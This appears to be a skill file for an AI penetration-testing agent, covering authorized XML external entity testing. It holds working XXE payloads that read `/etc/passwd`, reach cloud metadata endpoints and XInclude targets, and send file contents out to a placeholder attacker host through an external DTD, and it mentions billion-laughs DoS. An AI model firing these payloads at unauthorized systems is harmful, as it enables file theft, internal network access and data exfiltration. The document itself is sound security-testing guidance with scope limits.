---
name: xxe
description: "Invoke this skill when the task is authorized offensive testing for XML external entity injection: direct and out-of-band (OOB) file/data exfiltration via parameter entities, SSRF through an XML parser, billion-laughs/entity-expansion DoS awareness, and the non-obvious places XML still shows up (SOAP, SAML, DOCX/XLSX/ODT, SVG, RSS import, XMPP)."
---

# XXE: find the parser, read a file or reach inside, exfiltrate OOB when the response is silent

An XML parser error that mentions entities is a lead; **a file's own recognizable content, an internal service's signature, or a recorded out-of-band callback carrying exfiltrated data** is the finding. ARTEX's oracle judges XXE with the exact same function as SSRF (`agent/impact_judges.go`, `judgeSSRF`, invoked with "an XML external entity" as the claim's description) — because once a parser resolves an entity, what it fetches is indistinguishable from a server-side request: a `file://` entity reads disk, an `http://` entity reaches the network. That means XXE's proof bar is the union of both skills': the `lfi` skill's file-signature set (`/etc/passwd`'s `root:x:0:0:` form, `.env` secrets, PEM keys, and the rest) for local reads, and the `ssrf` skill's cloud-metadata/internal-service signatures for the network case — read both before writing a finding here.

## Step 1: find where XML is actually parsed

Not only an obvious `Content-Type: application/xml` API: SOAP endpoints, SAML authentication (the `SAMLResponse` parameter, base64-then-XML, is one of the highest-value XXE targets since it's often processed by a different, less-hardened library than the rest of the app), RSS/Atom feed import features, any file upload that accepts DOCX/XLSX/PPTX/ODT/ODS (all are ZIP archives of XML — unzip, inject into one of the inner `.xml` files, rezip, upload), SVG image upload/rendering (SVG is XML), XMPP/WebDAV/CalDAV endpoints, and a JSON API that also silently accepts XML on the same endpoint when the `Content-Type` is changed (a common gap: the framework's content negotiation accepts XML even though no feature intentionally uses it).

## Step 2: confirm with a direct, in-band read

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>
```

Substitute `&xxe;` into whatever field the parsed XML reflects back (an error message, an echoed field, a generated response). If the parser is fine with the DOCTYPE but the response never reflects the entity anywhere, move to Step 4 (OOB) rather than assuming it failed — in-band and blind are different, not a ladder where failing the first means no vulnerability.

## Step 3: SSRF through the parser

Same primitive, a network URL instead of `file://` — follow the `ssrf` skill's Step 2 in full (cloud metadata per provider, internal service banners) using `SYSTEM "http://169.254.169.254/latest/meta-data/"` etc. as the entity target instead of a fetched parameter. XXE-driven SSRF often reaches further than a normal SSRF sink because XML parsers are more likely to be an old, less-audited dependency than the app's own HTTP client.

## Step 4: out-of-band (OOB) exfiltration, when nothing is reflected

Blind XXE needs a two-step parameter-entity chain, because a parameter entity can only be used *outside* the main DTD subset, not directly in the document body — host the second stage yourself (a URL you control, or a path on infrastructure stood up for the engagement):

External DTD you host, e.g. at `http://<your-host>/evil.dtd`:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<canary>.<dnslog>/?x=%file;'>">
%eval;
%exfil;
```

Target payload:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<your-host>/evil.dtd"> %xxe; ]>
<foo>&exfil;</foo>
```

Use the `dnslog` tool for the exfiltration host, never a public OAST service, matching every other skill's OOB policy this session — a DNS-only canary still proves the *reach* (confirms SSRF/blind-XXE exists) even without content; an HTTP-capable canary additionally captures the exfiltrated file content in the request path/query, which is the stronger proof to cite.

When even the external-DTD fetch is blocked (an allowlist on outbound XML parsing, not just on the app's normal HTTP client — check this separately, it's a different code path), error-based exfiltration can still leak content a line at a time via a deliberately malformed entity that forces the parser to echo part of the file's content in its own error message — slower, but doesn't need any outbound network access from the target at all.

## Step 5: when entities are disabled, check nearby anyway

Many current XML libraries disable external entity resolution by default (`defusedxml` in Python, libxml2 with `LIBXML_NOENT` not set, Java's `javax.xml.parsers` with `disallow-doctype-decl` true by default in recent JDKs) — a parser that rejects your DOCTYPE isn't necessarily the end of XML as an attack surface on this target:
- **XInclude**, where `xi:include` is processed independently of external-entity settings, in a document the app builds from your input: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></foo>`.
- **Billion laughs / entity expansion**: nested internal entities expanding exponentially (`&lol9;` referencing ten `&lol8;`, each referencing ten `&lol7;`, down to a single character) causes memory exhaustion even with external entities fully disabled — a real finding on its own (denial of service) only where the engagement's rules of engagement explicitly permit a DoS-class test; otherwise note the exposure without triggering it.
- **DTD retrieval without entity resolution**: some parsers fetch an external DTD (for validation) while still refusing to resolve entities defined in it — this alone is a confirmable, lower-severity SSRF primitive (the DTD-fetch request itself), distinct from full XXE.

## Boundaries

- Read only enough of a file to identify it, same rule as the `lfi` skill.
- A billion-laughs/entity-expansion DoS probe is only run where the program's scope explicitly allows a denial-of-service test.
- OOB callbacks use `dnslog`, never a public OAST service.

## Reporting bar

Cite the request carrying the entity definition and the answer that either reflects the file's recognizable content directly, shows an internal-service signature (as the `ssrf` skill's reporting bar describes), or the `dnslog` callback record for the blind/OOB case. `judgeSSRF` (reused for this class) doubts a cited pair with nothing recognizable in either, and never refuses outright, since the parser's own fetch can legitimately produce whatever the internal target happens to answer.

## References

- PortSwigger Web Security Academy, XML external entity (XXE) injection: the in-band/OOB/blind taxonomy Steps 2–4 follow.
- OWASP XXE Prevention Cheat Sheet: the parser-hardening checks (XInclude, DTD retrieval, entity expansion limits) Step 5 draws from, read in reverse as attack surface.
- `lfi` and `ssrf` skills: the file-signature and internal-service proof bars this skill's reporting section defers to directly.
